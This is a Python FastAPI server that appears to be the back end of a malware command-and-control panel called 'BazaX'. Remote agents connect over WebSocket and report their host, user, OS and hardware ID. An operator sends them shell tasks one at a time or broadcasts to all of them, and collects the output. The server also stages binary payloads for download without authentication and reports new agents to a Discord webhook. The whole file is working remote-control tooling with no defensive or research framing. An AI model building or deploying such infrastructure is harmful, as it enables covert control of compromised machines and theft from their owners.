from __future__ import annotations

import asyncio
import hashlib
import secrets
import uuid
from contextlib import asynccontextmanager
from datetime import datetime, timedelta, timezone
from typing import Any

import httpx
from fastapi import (
    Depends,
    FastAPI,
    File,
    Form,
    HTTPException,
    Query,
    UploadFile,
    WebSocket,
    WebSocketDisconnect,
    status,
)
from fastapi.responses import FileResponse, JSONResponse
from fastapi.security import OAuth2PasswordBearer, OAuth2PasswordRequestForm
from jose import JWTError, jwt
from loguru import logger
from sqlalchemy import func, select
from sqlmodel import col
from sqlmodel.ext.asyncio.session import AsyncSession

from .config import get_settings
from .db import close_db, get_session, init_db
from .models import Agent, AgentEvent, AgentTask, StageFile, TaskStatus, utcnow
from .ws import manager

settings = get_settings()

oauth2_scheme = OAuth2PasswordBearer(tokenUrl="/api/auth/login", auto_error=False)


@asynccontextmanager
async def lifespan(app: FastAPI):
    settings.stage_path
    await init_db()
    logger.info("{} {} started", settings.app_name, settings.app_version)
    try:
        yield
    finally:
        await close_db()


app = FastAPI(
    title=settings.app_name,
    version=settings.app_version,
    lifespan=lifespan,
    docs_url="/docs",
)


def create_access_token(subject: str) -> str:
    expire = datetime.now(timezone.utc) + timedelta(minutes=settings.jwt_expire_minutes)
    payload = {"sub": subject, "exp": expire, "iat": datetime.now(timezone.utc)}
    return jwt.encode(payload, settings.jwt_secret, algorithm=settings.jwt_algorithm)


def decode_token(token: str) -> str:
    try:
        payload = jwt.decode(token, settings.jwt_secret, algorithms=[settings.jwt_algorithm])
    except JWTError as exc:
        raise HTTPException(status.HTTP_401_UNAUTHORIZED, "invalid token") from exc
    subject = payload.get("sub")
    if not subject:
        raise HTTPException(status.HTTP_401_UNAUTHORIZED, "invalid token payload")
    return subject


async def require_panel(token: str | None = Depends(oauth2_scheme)) -> str:
    if not token:
        raise HTTPException(status.HTTP_401_UNAUTHORIZED, "missing bearer token")
    return decode_token(token)


async def notify_discord(content: str, *, event: str = "info") -> None:
    if not settings.discord_events or not settings.discord_webhook_url:
        return
    payload = {
        "username": "BazaX",
        "embeds": [
            {
                "title": f"[{event}]",
                "description": content[:3900],
                "color": 0xE01B24,
                "timestamp": datetime.now(timezone.utc).isoformat(),
            }
        ],
    }
    try:
        async with httpx.AsyncClient(timeout=10) as client:
            await client.post(settings.discord_webhook_url, json=payload)
    except Exception as exc:
        logger.warning("discord webhook failed: {}", exc)


async def log_event(
    session: AsyncSession, agent_id: uuid.UUID, kind: str, message: str
) -> None:
    session.add(AgentEvent(agent_id=agent_id, kind=kind, message=message[:2000]))
    await session.commit()
    await manager.broadcast_panels(
        {"type": "event", "agent_id": str(agent_id), "kind": kind, "message": message}
    )


async def get_agent_or_404(session: AsyncSession, agent_id: str) -> Agent:
    try:
        uid = uuid.UUID(agent_id)
    except ValueError as exc:
        raise HTTPException(400, "bad agent id") from exc
    agent = await session.get(Agent, uid)
    if agent is None:
        raise HTTPException(404, "agent not found")
    return agent


async def dispatch_task(
    session: AsyncSession, agent: Agent, kind: str, payload: dict[str, Any]
) -> AgentTask:
    task = AgentTask(agent_id=agent.id, kind=kind, payload=payload)
    session.add(task)
    await session.commit()
    await session.refresh(task)

    delivered = await manager.send_to_agent(
        str(agent.id),
        {"type": "task", "task_id": str(task.id), "kind": kind, "payload": payload},
    )
    if delivered:
        task.status = TaskStatus.sent
        await session.commit()

    await manager.broadcast_panels(
        {
            "type": "task_created",
            "task": {
                "id": str(task.id),
                "agent_id": str(agent.id),
                "kind": kind,
                "payload": payload,
                "status": task.status.value,
            },
        }
    )
    return task


@app.get("/health")
async def health() -> dict[str, Any]:
    return {
        "status": "ok",
        "version": settings.app_version,
        "agents_online": len(manager.online_ids),
    }


@app.get("/api/meta")
async def meta(_: str = Depends(require_panel)) -> dict[str, Any]:
    return {
        "app": settings.app_name,
        "version": settings.app_version,
        "task_timeout": settings.task_timeout,
        "max_upload_mb": settings.max_upload_mb,
    }


@app.post("/api/auth/login")
async def login(form: OAuth2PasswordRequestForm = Depends()) -> dict[str, str]:
    user_ok = secrets.compare_digest(form.username, settings.panel_user)
    pass_ok = secrets.compare_digest(form.password, settings.panel_password)
    if not (user_ok and pass_ok):
        raise HTTPException(status.HTTP_401_UNAUTHORIZED, "bad credentials")
    await notify_discord(f"Panel login: `{form.username}`", event="auth")
    return {
        "access_token": create_access_token(form.username),
        "token_type": "bearer",
        "expires_in": str(settings.jwt_expire_minutes * 60),
    }


@app.get("/api/auth/me")
async def me(subject: str = Depends(require_panel)) -> dict[str, str]:
    return {"user": subject}


@app.get("/api/agents")
async def list_agents(
    online_only: bool = False,
    limit: int = Query(200, le=1000),
    session: AsyncSession = Depends(get_session),
    _: str = Depends(require_panel),
) -> list[dict[str, Any]]:
    stmt = select(Agent).order_by(col(Agent.last_seen).desc()).limit(limit)
    if online_only:
        stmt = stmt.where(col(Agent.online).is_(True))
    agents = (await session.exec(stmt)).all()
    return [
        {
            "id": str(a.id),
            "hostname": a.hostname,
            "username": a.username,
            "os": a.os_name,
            "arch": a.arch,
            "ip": a.ip,
            "version": a.version,
            "tags": a.tags,
            "online": manager.is_online(str(a.id)),
            "first_seen": a.first_seen.isoformat(),
            "last_seen": a.last_seen.isoformat(),
        }
        for a in agents
    ]


@app.get("/api/agents/{agent_id}")
async def agent_detail(
    agent_id: str,
    session: AsyncSession = Depends(get_session),
    _: str = Depends(require_panel),
) -> dict[str, Any]:
    agent = await get_agent_or_404(session, agent_id)
    events = (
        await session.exec(
            select(AgentEvent)
            .where(col(AgentEvent.agent_id) == agent.id)
            .order_by(col(AgentEvent.created_at).desc())
            .limit(100)
        )
    ).all()
    return {
        "id": str(agent.id),
        "hostname": agent.hostname,
        "username": agent.username,
        "os": agent.os_name,
        "arch": agent.arch,
        "ip": agent.ip,
        "version": agent.version,
        "online": manager.is_online(str(agent.id)),
        "events": [
            {"kind": e.kind, "message": e.message, "at": e.created_at.isoformat()}
            for e in events
        ],
    }


@app.delete("/api/agents/{agent_id}")
async def delete_agent(
    agent_id: str,
    session: AsyncSession = Depends(get_session),
    _: str = Depends(require_panel),
) -> dict[str, str]:
    agent = await get_agent_or_404(session, agent_id)
    await session.delete(agent)
    await session.commit()
    return {"deleted": str(agent.id)}


@app.post("/api/agents/{agent_id}/tasks")
async def create_task(
    agent_id: str,
    kind: str = Form("shell"),
    payload_json: str = Form("{}"),
    session: AsyncSession = Depends(get_session),
    _: str = Depends(require_panel),
) -> dict[str, Any]:
    import json

    agent = await get_agent_or_404(session, agent_id)
    try:
        payload = json.loads(payload_json) if payload_json else {}
    except json.JSONDecodeError as exc:
        raise HTTPException(400, "payload_json is not valid JSON") from exc
    task = await dispatch_task(session, agent, kind, payload)
    return {"task_id": str(task.id), "status": task.status.value}


@app.get("/api/agents/{agent_id}/tasks")
async def list_tasks(
    agent_id: str,
    limit: int = Query(50, le=500),
    session: AsyncSession = Depends(get_session),
    _: str = Depends(require_panel),
) -> list[dict[str, Any]]:
    agent = await get_agent_or_404(session, agent_id)
    tasks = (
        await session.exec(
            select(AgentTask)
            .where(col(AgentTask.agent_id) == agent.id)
            .order_by(col(AgentTask.created_at).desc())
            .limit(limit)
        )
    ).all()
    return [
        {
            "id": str(t.id),
            "kind": t.kind,
            "payload": t.payload,
            "status": t.status.value,
            "output": t.output,
            "error": t.error,
            "created_at": t.created_at.isoformat(),
        }
        for t in tasks
    ]


@app.get("/api/tasks/{task_id}")
async def task_detail(
    task_id: str,
    session: AsyncSession = Depends(get_session),
    _: str = Depends(require_panel),
) -> dict[str, Any]:
    task = await session.get(AgentTask, uuid.UUID(task_id))
    if task is None:
        raise HTTPException(404, "task not found")
    return {
        "id": str(task.id),
        "agent_id": str(task.agent_id),
        "kind": task.kind,
        "status": task.status.value,
        "output": task.output,
        "error": task.error,
    }


@app.post("/api/stage/upload")
async def upload_stage(
    file: UploadFile = File(...),
    session: AsyncSession = Depends(get_session),
    _: str = Depends(require_panel),
) -> dict[str, Any]:
    limit = settings.max_upload_mb * 1024 * 1024
    digest = hashlib.sha256()
    size = 0
    target_id = uuid.uuid4()
    target = settings.stage_path / f"{target_id}.bin"

    with target.open("wb") as fh:
        while chunk := await file.read(1024 * 256):
            size += len(chunk)
            if size > limit:
                fh.close()
                target.unlink(missing_ok=True)
                raise HTTPException(413, f"file exceeds {settings.max_upload_mb} MB")
            digest.update(chunk)
            fh.write(chunk)

    record = StageFile(
        id=target_id,
        filename=file.filename or "blob.bin",
        size=size,
        sha256=digest.hexdigest(),
    )
    session.add(record)
    await session.commit()
    await notify_discord(
        f"Staged `{record.filename}` ({size} bytes) sha256 `{record.sha256[:16]}…`",
        event="stage",
    )
    return {
        "id": str(record.id),
        "filename": record.filename,
        "size": size,
        "sha256": record.sha256,
        "url": f"/api/stage/{record.id}",
    }


@app.get("/api/stage")
async def list_stage(
    session: AsyncSession = Depends(get_session),
    _: str = Depends(require_panel),
) -> list[dict[str, Any]]:
    files = (
        await session.exec(select(StageFile).order_by(col(StageFile.created_at).desc()).limit(200))
    ).all()
    return [
        {
            "id": str(f.id),
            "filename": f.filename,
            "size": f.size,
            "sha256": f.sha256,
            "downloads": f.downloads,
            "created_at": f.created_at.isoformat(),
        }
        for f in files
    ]


@app.get("/api/stage/{file_id}")
async def download_stage(
    file_id: str,
    session: AsyncSession = Depends(get_session),
) -> FileResponse:
    try:
        uid = uuid.UUID(file_id)
    except ValueError as exc:
        raise HTTPException(400, "bad file id") from exc
    record = await session.get(StageFile, uid)
    if record is None:
        raise HTTPException(404, "file not found")
    path = settings.stage_path / f"{record.id}.bin"
    if not path.exists():
        raise HTTPException(410, "file payload missing")
    record.downloads += 1
    await session.commit()
    return FileResponse(path, filename=record.filename, media_type="application/octet-stream")


@app.websocket("/ws/agent")
async def ws_agent(
    ws: WebSocket,
    agent_key: str | None = Query(default=None),
    session: AsyncSession = Depends(get_session),
) -> None:
    await ws.accept()

    agent = None
    if agent_key:
        agent = (await session.exec(select(Agent).where(col(Agent.key) == agent_key))).first()

    issued_key = False
    if agent is None:
        agent = Agent(key=secrets.token_urlsafe(32), ip=ws.client.host if ws.client else "")
        session.add(agent)
        await session.commit()
        await session.refresh(agent)
        issued_key = True

    agent.online = True
    agent.last_seen = utcnow()
    agent.ip = ws.client.host if ws.client else agent.ip
    await session.commit()

    conn = await manager.register_agent(str(agent.id), ws)
    await conn.send({"type": "hello_ack", "agent_id": str(agent.id), "key": agent.key})
    await manager.broadcast_panels(
        {"type": "agent_online", "agent_id": str(agent.id), "hostname": agent.hostname}
    )
    if issued_key:
        await notify_discord(
            f"New agent registered `{agent.hostname or 'unknown'}` from `{agent.ip}`",
            event="new-agent",
        )

    pending = (
        await session.exec(
            select(AgentTask).where(
                col(AgentTask.agent_id) == agent.id,
                col(AgentTask.status) == TaskStatus.pending,
            )
        )
    ).all()
    for task in pending:
        if await conn.send(
            {"type": "task", "task_id": str(task.id), "kind": task.kind, "payload": task.payload}
        ):
            task.status = TaskStatus.sent
    await session.commit()

    try:
        while True:
            data = await ws.receive_json()
            mtype = data.get("type")

            if mtype == "hello":
                agent.hostname = str(data.get("hostname", ""))[:120]
                agent.username = str(data.get("username", ""))[:120]
                agent.os_name = str(data.get("os", ""))[:120]
                agent.arch = str(data.get("arch", ""))[:40]
                agent.version = str(data.get("version", ""))[:32]
                agent.hwid = str(data.get("hwid", ""))[:128]
                tags = data.get("tags") or []
                agent.tags = [str(t)[:32] for t in tags][:16]
                agent.last_seen = utcnow()
                await session.commit()
                await manager.broadcast_panels(
                    {
                        "type": "agent_info",
                        "agent_id": str(agent.id),
                        "hostname": agent.hostname,
                        "username": agent.username,
                        "os": agent.os_name,
                    }
                )
                await notify_discord(
                    f"Agent `{agent.hostname}` / `{agent.username}` / `{agent.os_name}`",
                    event="agent-hello",
                )

            elif mtype == "heartbeat":
                agent.last_seen = utcnow()
                agent.online = True
                await session.commit()

            elif mtype == "log":
                await log_event(
                    session, agent.id, str(data.get("kind", "log")), str(data.get("message", ""))
                )

            elif mtype == "task_result":
                task_id = data.get("task_id")
                try:
                    task = await session.get(AgentTask, uuid.UUID(str(task_id)))
                except (ValueError, TypeError):
                    continue
                if task is None or task.agent_id != agent.id:
                    continue
                ok = bool(data.get("ok"))
                task.status = TaskStatus.done if ok else TaskStatus.failed
                task.output = str(data.get("output", ""))[:200_000]
                task.error = str(data.get("error", ""))[:4000]
                task.finished_at = utcnow()
                await session.commit()
                await manager.broadcast_panels(
                    {
                        "type": "task_result",
                        "task_id": str(task.id),
                        "agent_id": str(agent.id),
                        "kind": task.kind,
                        "ok": ok,
                        "output": task.output,
                        "error": task.error,
                    }
                )

            elif mtype == "bye":
                break

    except WebSocketDisconnect:
        pass
    except Exception as exc:
        logger.exception("agent ws error: {}", exc)
    finally:
        if await manager.unregister_agent(str(agent.id), ws):
            agent.online = False
            await session.commit()
            await manager.broadcast_panels({"type": "agent_offline", "agent_id": str(agent.id)})


@app.websocket("/ws/panel")
async def ws_panel(
    ws: WebSocket,
    token: str | None = Query(default=None),
    session: AsyncSession = Depends(get_session),
) -> None:
    if not token:
        await ws.close(code=4401, reason="missing token")
        return
    try:
        decode_token(token)
    except HTTPException:
        await ws.close(code=4401, reason="bad token")
        return

    await ws.accept()
    await manager.register_panel(ws)
    await ws.send_json({"type": "panel_ready", "online": manager.online_ids})

    try:
        while True:
            data = await ws.receive_json()
            mtype = data.get("type")

            if mtype == "ping":
                await ws.send_json({"type": "pong"})

            elif mtype == "task":
                agent = await get_agent_or_404(session, str(data.get("agent_id")))
                task = await dispatch_task(
                    session,
                    agent,
                    str(data.get("kind", "shell")),
                    data.get("payload") or {},
                )
                await ws.send_json({"type": "task_created", "task_id": str(task.id)})

            elif mtype == "broadcast":
                payload = {
                    "type": "task",
                    "kind": str(data.get("kind", "shell")),
                    "payload": data.get("payload") or {},
                }
                for agent_id in manager.online_ids:
                    agent = await get_agent_or_404(session, agent_id)
                    task = await dispatch_task(session, agent, payload["kind"], payload["payload"])
                    await ws.send_json({"type": "task_created", "task_id": str(task.id)})

            elif mtype == "subscribe":
                await ws.send_json({"type": "agents", "online": manager.online_ids})

    except WebSocketDisconnect:
        pass
    except Exception as exc:
        logger.exception("panel ws error: {}", exc)
    finally:
        await manager.unregister_panel(ws)


@app.exception_handler(HTTPException)
async def http_error(_request, exc: HTTPException) -> JSONResponse:
    return JSONResponse({"error": exc.detail}, status_code=exc.status_code)
